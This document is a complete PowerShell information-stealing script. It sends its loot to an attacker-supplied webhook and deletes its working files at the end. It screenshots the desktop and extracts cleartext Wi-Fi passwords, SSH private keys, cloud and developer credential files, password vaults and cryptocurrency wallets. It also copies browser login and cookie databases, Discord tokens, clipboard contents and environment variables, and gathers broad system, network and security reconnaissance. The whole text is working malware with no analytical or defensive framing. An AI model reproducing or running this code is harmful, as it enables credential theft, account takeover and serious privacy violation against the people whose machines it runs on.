param([string]$Hook)
if (-not $Hook) { exit 1 }

$ProgressPreference = 'SilentlyContinue'
$ErrorActionPreference = 'SilentlyContinue'
Add-Type -AssemblyName System.Net.Http, System.Windows.Forms, System.Drawing

$Tag = "$env:COMPUTERNAME-$env:USERNAME"
$out = Join-Path $env:TEMP ("dmp_" + [guid]::NewGuid().ToString("N").Substring(0,8))
$creds = Join-Path $out "creds"
New-Item -ItemType Directory $creds -Force | Out-Null
$R = Join-Path $out "report.txt"
$script:buf = ""
$script:Gate = [datetime]::MinValue

function Throttle {
  $d = ([datetime]::UtcNow - $script:Gate).TotalMilliseconds
  if ($d -lt 1050) { Start-Sleep -Milliseconds ([int](1050 - $d)) }
  $script:Gate = [datetime]::UtcNow
}
function Send($txt) {
  if (-not $txt.Trim()) { return }
  Throttle
  $json = @{ content = $txt } | ConvertTo-Json -Compress
  for ($i = 0; $i -lt 3; $i++) {
    try { Invoke-WebRequest -Uri $Hook -Method Post -ContentType 'application/json' -Body $json -UseBasicParsing -TimeoutSec 20 | Out-Null; return }
    catch {
      if ([int]$_.Exception.Response.StatusCode -eq 429) { Start-Sleep -Milliseconds 1300; continue }
      Start-Sleep -Milliseconds 400
    }
  }
}
function Post-Text($body) {
  $max = 1800; $cur = ""
  foreach ($line in ($body -split "`n")) {
    if (($cur.Length + $line.Length + 1) -gt $max) { Send $cur; $cur = "" }
    $cur += $line + "`n"
  }
  Send $cur
}
function Post-File($path, $note) {
  if (-not (Test-Path $path)) { return }
  if ((Get-Item $path).Length -gt 7MB) { return }
  Throttle
  try {
    $client = New-Object System.Net.Http.HttpClient
    $client.Timeout = [TimeSpan]::FromSeconds(60)
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $bytes = [IO.File]::ReadAllBytes($path)
    $bc = New-Object System.Net.Http.ByteArrayContent($bytes, 0, $bytes.Length)
    $bc.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $mp.Add($bc, "file", [IO.Path]::GetFileName($path))
    $mp.Add((New-Object System.Net.Http.StringContent((@{ content = $note } | ConvertTo-Json -Compress))), "payload_json")
    $client.PostAsync($Hook, $mp).GetAwaiter().GetResult() | Out-Null
    $client.Dispose()
  } catch {}
}
function L($t) { Add-Content -Path $R -Value $t -Encoding UTF8; $script:buf += "$t`n" }
function Flush { if ($script:buf.Trim().Length) { Post-Text $script:buf; $script:buf = "" } }

# ---------- HANDSHAKE ----------
$admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
$pub = "n/a"; try { $pub = (Invoke-RestMethod 'https://api.ipify.org?format=json' -TimeoutSec 6).ip } catch {}
$geo = "n/a"; try { $geo = (Invoke-RestMethod 'http://ip-api.com/json/' -TimeoutSec 6) | ConvertTo-Json -Compress } catch {}
L "**$Tag** | $(Get-Date -Format u) | admin=$admin | $pub"
L "geo: $geo"
Flush

# ---------- SCREENSHOT (immediate) ----------
$shot = Join-Path $out "screen.png"
try {
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height
  $g = [System.Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $bmp.Save($shot, [System.Drawing.Imaging.ImageFormat]::Png)
  $g.Dispose(); $bmp.Dispose()
} catch {}
Post-File $shot "screen $Tag"

# ---------- WIFI ----------
L "`n=== WIFI (current) ==="
(netsh wlan show interfaces) | Select-String "SSID|BSSID|Signal|Authentication|Cipher|Radio|Channel" | ForEach-Object { L $_.Line.Trim() }
L "`n=== WIFI (cleartext PSKs) ==="
$profiles = (netsh wlan show profiles) | Select-String "All User Profile" | ForEach-Object { ($_ -split ':',2)[1].Trim() }
foreach ($p in $profiles) {
  $d = netsh wlan show profile name="$p" key=clear
  $k = ($d | Select-String "Key Content" | ForEach-Object { ($_ -split ':',2)[1].Trim() }) -join ''
  $a = ($d | Select-String "Authentication" | Select-Object -First 1 | ForEach-Object { ($_ -split ':',2)[1].Trim() })
  L "SSID: $p | Auth: $a | PSK: $k"
}
Flush
$wf = Join-Path $out "wifi"; New-Item -ItemType Directory $wf -Force | Out-Null
netsh wlan export profile key=clear folder="$wf" | Out-Null
$wz = Join-Path $out "wifi.zip"; Compress-Archive -Path "$wf\*" -DestinationPath $wz -Force
Post-File $wz "wifi profiles (xml, cleartext)"

# ---------- CREDENTIAL FILE HARVEST ----------
$targets = @(
  ".aws\credentials",".aws\config",".azure\azureProfile.json",".kube\config",".docker\config.json",
  ".gitconfig",".git-credentials",".npmrc",".netrc",".pgpass",".my.cnf",
  ".terraform.d\credentials.tfrc.json",".ssh\config",".ssh\known_hosts",
  "AppData\Roaming\FileZilla\sitemanager.xml","AppData\Roaming\FileZilla\recentservers.xml",
  "AppData\Roaming\WinSCP.ini","AppData\Roaming\gcloud\credentials.db",
  "AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt",
  "AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\Visual Studio Code Host_history.txt",
  "AppData\Roaming\Code\User\settings.json",
  "AppData\Roaming\discord\Local Storage\leveldb","AppData\Roaming\discord\Network\Persistent Cookies",
  "AppData\Roaming\Telegram Desktop\tdata","AppData\Roaming\Slack\storage",
  "AppData\Roaming\Exodus\exodus.wallet","AppData\Roaming\Electrum\wallets",
  "AppData\Roaming\OpenVPN\profiles","AppData\Roaming\OpenVPN Connect\profiles",
  "AppData\Local\Microsoft\OneDrive\settings"
)
foreach ($t in $targets) {
  $full = Join-Path $env:USERPROFILE $t
  if (Test-Path $full) {
    $safe = ($t -replace '[\\/:*?"<>|]', '_')
    try {
      if ((Get-Item $full).PSIsContainer) { Copy-Item $full (Join-Path $creds $safe) -Recurse -Force -EA 0 }
      else { Copy-Item $full (Join-Path $creds $safe) -Force -EA 0 }
      L "harvested: $t"
    } catch {}
  }
}
foreach ($pat in @("*.kdbx","*.ovpn","*.pem","*.ppk","wallet.dat","id_rsa","id_ed25519",".env")) {
  Get-ChildItem $env:USERPROFILE -Recurse -Depth 5 -Filter $pat -File -EA 0 | Select-Object -First 25 | ForEach-Object {
    $safe = "scan_" + ($_.FullName -replace '[\\/:*?"<>|]', '_')
    Copy-Item $_.FullName (Join-Path $creds $safe) -Force -EA 0
    L "found: $($_.FullName)"
  }
}
L "`n=== SSH PRIVATE KEYS ==="
Get-ChildItem "$env:USERPROFILE\.ssh\id_*" -Exclude "*.pub" -EA 0 | ForEach-Object { L "--- $($_.Name) ---"; L (Get-Content $_.FullName -Raw) }
Flush
$cz = Join-Path $out "creds.zip"
if ((Get-ChildItem $creds -EA 0).Count) { Compress-Archive -Path "$creds\*" -DestinationPath $cz -Force; Post-File $cz "credential files ($Tag)" }

# ---------- BROWSERS ----------
$bz = Join-Path $out "browsers"
$bpaths = @{
  Chrome = "$env:LOCALAPPDATA\Google\Chrome\User Data"
  Edge   = "$env:LOCALAPPDATA\Microsoft\Edge\User Data"
  Brave  = "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data"
  Vivaldi = "$env:LOCALAPPDATA\Vivaldi\User Data"
  Opera  = "$env:APPDATA\Opera Software\Opera Stable"
}
foreach ($k in $bpaths.Keys) {
  $root = $bpaths[$k]
  if (-not (Test-Path $root)) { continue }
  $dest = Join-Path $bz $k; New-Item -ItemType Directory $dest -Force | Out-Null
  Copy-Item (Join-Path $root "Local State") $dest -Force -EA 0
  Get-ChildItem $root -Directory -EA 0 | Where-Object { $_.Name -eq "Default" -or $_.Name -like "Profile*" } | ForEach-Object {
    $pd = Join-Path $dest $_.Name; New-Item -ItemType Directory $pd -Force | Out-Null
    foreach ($f in @("Login Data","Cookies","History","Web Data","Bookmarks","Preferences")) {
      Copy-Item (Join-Path $_.FullName $f) $pd -Force -EA 0
    }
  }
  L "browser copied: $k"
}
$ff = "$env:APPDATA\Mozilla\Firefox\Profiles"
if (Test-Path $ff) {
  Get-ChildItem $ff -Directory | ForEach-Object {
    $dest = Join-Path $bz ("Firefox_" + $_.Name); New-Item -ItemType Directory $dest -Force | Out-Null
    foreach ($f in @("logins.json","key4.db","places.sqlite","cookies.sqlite","cert9.db")) {
      Copy-Item (Join-Path $_.FullName $f) $dest -Force -EA 0
    }
    L "firefox copied: $($_.Name)"
  }
}
Get-ChildItem $bz -Directory -EA 0 | ForEach-Object {
  $z = Join-Path $out ("br_" + $_.Name + ".zip")
  Compress-Archive -Path "$($_.FullName)\*" -DestinationPath $z -Force -EA 0
  Post-File $z "browser data: $($_.Name)"
}

# ---------- SYSTEM ----------
L "`n=== SYSTEM ==="
$os = Get-CimInstance Win32_OperatingSystem; $cs = Get-CimInstance Win32_ComputerSystem
L "OS: $($os.Caption) $($os.Version) build $($os.BuildNumber) | Installed: $($os.InstallDate)"
L "Uptime: $((Get-Date) - $os.LastBootUpTime) | Boot: $($os.LastBootUpTime)"
L "Arch: $env:PROCESSOR_ARCHITECTURE | CPU: $((Get-CimInstance Win32_Processor).Name)"
L "RAM: $([math]::Round($cs.TotalPhysicalMemory/1GB,1)) GB | Model: $($cs.Manufacturer) $($cs.Model)"
L "Serial: $((Get-CimInstance Win32_BIOS).SerialNumber) | UUID: $((Get-CimInstance Win32_ComputerSystemProduct).UUID)"
L "Domain: $($cs.Domain) | Workgroup: $($cs.Workgroup) | PartOfDomain: $($cs.PartOfDomain)"
L "Admin: $admin | UAC: $((Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System').EnableLUA)"
L "Timezone: $((Get-TimeZone).Id) | Locale: $((Get-Culture).Name) | Kbd: $((Get-WinUserLanguageList).LanguageTag -join ',')"
L "SecureBoot: $(try { Confirm-SecureBootUEFI } catch { 'n/a' }) | TPM: $((Get-CimInstance -Namespace root/cimv2/security/microsofttpm -Class Win32_Tpm -EA 0).IsEnabled_InitialValue)"
L "Hypervisor: $((Get-CimInstance Win32_ComputerSystem).HypervisorPresent)"
L "Displays: $(Get-CimInstance Win32_VideoController | ForEach-Object { "$($_.Name) $($_.CurrentHorizontalResolution)x$($_.CurrentVerticalResolution)" })"
L "ProductKey: $((Get-CimInstance SoftwareLicensingService).OA3xOriginalProductKey)"
L (slmgr /dli 2>&1 | Out-String)
L (Get-CimInstance Win32_Battery | ForEach-Object { "Battery: $($_.Name) $($_.EstimatedChargeRemaining)%" })
Flush

# ---------- USERS / PRIVS ----------
L "`n=== LOCAL USERS ==="
Get-LocalUser | ForEach-Object { L "$($_.Name) enabled=$($_.Enabled) lastlogon=$($_.LastLogon) desc=$($_.Description)" }
L "--- Administrators ---"; Get-LocalGroupMember -Group "Administrators" | ForEach-Object { L "$($_.Name) [$($_.ObjectClass)]" }
L "--- All groups ---"; Get-LocalGroup | ForEach-Object { L $_.Name }
L "`n=== SESSIONS ==="; L (query user 2>&1 | Out-String)
L "`n=== WHOAMI /ALL ==="; L (whoami /all 2>&1 | Out-String)
L "`n=== CMDKEY ==="; L (cmdkey /list 2>&1 | Out-String)
L "`n=== DOMAIN ==="; L (net user /domain 2>&1 | Out-String)
Flush

# ---------- SECURITY ----------
L "`n=== AV ==="
(Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct).displayName | ForEach-Object { L $_ }
L (Get-MpComputerStatus | Select-Object AMServiceEnabled,RealTimeProtectionEnabled,AntivirusSignatureVersion,BehaviorMonitorEnabled | Format-List | Out-String)
L "`n=== DEFENDER EXCLUSIONS ==="; L ((Get-MpPreference).ExclusionPath -join "`n"); L ((Get-MpPreference).ExclusionExtension -join "`n")
L "`n=== FIREWALL ==="; L (netsh advfirewall show allprofiles 2>&1 | Out-String)
L "`n=== BITLOCKER ==="; L (manage-bde -status 2>&1 | Out-String)
L "`n=== PROXY ==="; L (netsh winhttp show proxy 2>&1 | Out-String)
L ((Get-ItemProperty 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Internet Settings' -EA 0).ProxyServer)
L "`n=== RDP ==="; L "Enabled: $((Get-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -EA 0).fDenyTSConnections)"
L "`n=== PATCHES (last 30) ==="
Get-HotFix | Sort-Object InstalledOn -Desc | Select-Object -First 30 | ForEach-Object { L "$($_.InstalledOn) $($_.HotFixID) $($_.Description)" }
Flush

# ---------- NETWORK ----------
L "`n=== NETWORK ==="
L "Public: $pub"
Get-NetIPConfiguration | ForEach-Object { L "Adapter $($_.InterfaceAlias) | IP $($_.IPv4Address.IPAddress) | GW $($_.IPv4DefaultGateway.NextHop) | DNS $($_.DNSServer.ServerAddresses -join ',')" }
Get-NetAdapter | ForEach-Object { L "MAC $($_.Name): $($_.MacAddress) [$($_.Status)] $($_.LinkSpeed)" }
L "`n=== ROUTES ==="; L (route print 2>&1 | Out-String)
L "`n=== ARP ==="; L (arp -a 2>&1 | Out-String)
L "`n=== SHARES ==="; L (net share 2>&1 | Out-String)
L "`n=== MAPPED DRIVES ==="; L (net use 2>&1 | Out-String)
L "`n=== HOSTS FILE ==="; L (Get-Content "$env:SystemRoot\System32\drivers\etc\hosts" -EA 0 | Out-String)
L "`n=== DNS CACHE (60) ==="; L ((ipconfig /displaydns 2>&1 | Select-Object -First 60) -join "`n")
L "`n=== VPN ==="; L (Get-VpnConnection -EA 0 | Format-List | Out-String)
L "`n=== BLUETOOTH ==="; L (Get-PnpDevice -Class Bluetooth -EA 0 | ForEach-Object { "$($_.Status) $($_.FriendlyName)" } | Out-String)
L "`n=== USB HISTORY ==="; L (Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Enum\USBSTOR\*\*' -EA 0 | ForEach-Object { "$($_.FriendlyName) $($_.Mfg)" } | Out-String)
L "`n=== PRINTERS ==="; L (Get-Printer -EA 0 | Format-Table Name,DriverName,PortName -AutoSize | Out-String)
Flush

# ---------- PROCESSES / SERVICES ----------
L "`n=== PROCESSES (cmdline) ==="
Get-CimInstance Win32_Process | Sort-Object WorkingSetSize -Desc | Select-Object -First 80 | ForEach-Object { L "$($_.ProcessId) $($_.Name) :: $($_.CommandLine)" }
L "`n=== SERVICES (auto) ==="
Get-CimInstance Win32_Service | Where-Object { $_.StartMode -eq 'Auto' } | ForEach-Object { L "$($_.State) $($_.Name) :: $($_.PathName)" }
L "`n=== LISTENING ==="; L (Get-NetTCPConnection -State Listen | Select-Object LocalAddress,LocalPort,OwningProcess | Sort-Object LocalPort | Format-Table -AutoSize | Out-String)
L "`n=== ESTABLISHED ==="; L (Get-NetTCPConnection -State Established | Select-Object RemoteAddress,RemotePort,OwningProcess | Format-Table -AutoSize | Out-String)
Flush

# ---------- PERSISTENCE ----------
L "`n=== RUN KEYS ==="
"HKLM:\Software\Microsoft\Windows\CurrentVersion\Run","HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Run","HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" | ForEach-Object {
  L "-- $_ --"; (Get-ItemProperty $_ -EA 0).PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { L "$($_.Name) = $($_.Value)" }
}
L "`n=== STARTUP FOLDERS ==="
"$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup","$env:ProgramData\Microsoft\Windows\Start Menu\Programs\Startup" | ForEach-Object { Get-ChildItem $_ -EA 0 | ForEach-Object { L $_.FullName } }
L "`n=== SCHEDULED TASKS (non-MS) ==="
Get-ScheduledTask -EA 0 | Where-Object { $_.TaskPath -notlike '\Microsoft\*' } | ForEach-Object { L "$($_.TaskPath)$($_.TaskName) [$($_.State)]" }
Flush

# ---------- SOFTWARE / FILES ----------
L "`n=== SOFTWARE ==="
Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\Software\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*","HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*" |
  Where-Object DisplayName | ForEach-Object { L "$($_.DisplayName) $($_.DisplayVersion) [$($_.Publisher)]" }
L "`n=== WSL ==="; L (wsl -l -v 2>&1 | Out-String)
L "`n=== RECENT ==="
Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" | Sort-Object LastWriteTime -Desc | Select-Object -First 60 | ForEach-Object { L "$($_.LastWriteTime) $($_.Name)" }
L "`n=== DESKTOP/DOWNLOADS/DOCUMENTS/ONEDRIVE ==="
"Desktop","Downloads","Documents","OneDrive" | ForEach-Object {
  $d = [Environment]::GetFolderPath($_); if ($d) { L "-- $_ --"; Get-ChildItem $d -EA 0 | ForEach-Object { L $_.Name } }
}
L "`n=== DISCORD TOKENS ==="
Get-ChildItem "$env:APPDATA\discord\Local Storage\leveldb\*.ldb" -EA 0 | ForEach-Object {
  Select-String -Path $_.FullName -Pattern '[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}' -AllMatches | ForEach-Object { $_.Matches.Value } | Select-Object -Unique | ForEach-Object { L $_ }
}
L "`n=== CLIPBOARD ==="; L (Get-Clipboard -Raw -EA 0)
L "`n=== ENV ==="; Get-ChildItem Env: | ForEach-Object { L "$($_.Name)=$($_.Value)" }
Flush

# ---------- FINAL ARCHIVE ----------
$zip = Join-Path $env:TEMP ("dump_$Tag.zip")
Compress-Archive -Path "$out\*" -DestinationPath $zip -Force -EA 0
Post-File $zip "FULL DUMP $Tag"
Send "done: $Tag"
Remove-Item $out -Recurse -Force
Remove-Item $zip -Force